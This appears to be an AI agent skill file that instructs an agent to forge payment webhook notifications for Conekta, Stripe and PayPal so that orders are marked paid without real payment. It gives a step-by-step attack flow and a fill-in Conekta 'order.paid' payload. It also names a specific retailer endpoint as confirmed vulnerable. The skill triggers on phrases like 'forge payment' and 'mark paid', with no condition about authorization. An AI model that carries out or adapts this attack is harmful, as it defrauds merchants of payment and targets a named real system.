---
name: webhook-payment-injection
description: Forge payment webhook notifications (Conekta, Stripe, PayPal IPN) to mark orders as paid without actual payment. Use when the user mentions webhook injection, forge payment, mark paid, Conekta, payment notification bypass.
category: custom
sources: phenom.ai, strix (Apache-2.0), artex, claude-red
---

---
name: webhook-payment-injection
description: Forge payment webhook notifications (Conekta, Stripe, PayPal IPN) to mark orders as paid without actual payment. Use when the user mentions webhook injection, forge payment, mark paid, Conekta, payment notification bypass.
---

# Webhook Payment Injection

## When to use
Target has a webhook endpoint that processes payment notifications from a gateway (Conekta, Stripe, etc.) without verifying the signature/origin.

## Attack flow
1. Find webhook URL in configs, JS bundles, or DB (logs_respuesta_pagos)
2. GET the endpoint — if 405 (Method Not Allowed POST only) = promising
3. POST a crafted `order.paid` event with fabricated order data
4. If 200 "Información recibida" without signature validation = VULN

## Conekta payload template
```json
{
  "data": {"object": {
    "livemode": false,
    "amount": 99900,
    "currency": "MXN",
    "payment_status": "paid",
    "customer_info": {"email": "x@x.com", "name": "Test"},
    "object": "order",
    "id": "ord_FORGE_XXXXX",
    "metadata": {"order_number": TARGET_ORDER},
    "charges": {"data": [{"status": "paid", "amount": 99900,
      "payment_method": {"type": "oxxo", "reference": "98000099999999"}}]}
  }},
  "type": "order.paid",
  "livemode": false
}
```

## Validation checks
- Does the endpoint check `Digest` or `X-Conekta-Hmac` header?
- Does it validate the order exists before marking paid?
- Does it check `livemode` flag?

## Evidence
- Claroshop: `seapi.dev.sears.com.mx/pse/pago-conekta` confirmed vulnerable (200 OK, no signature check)
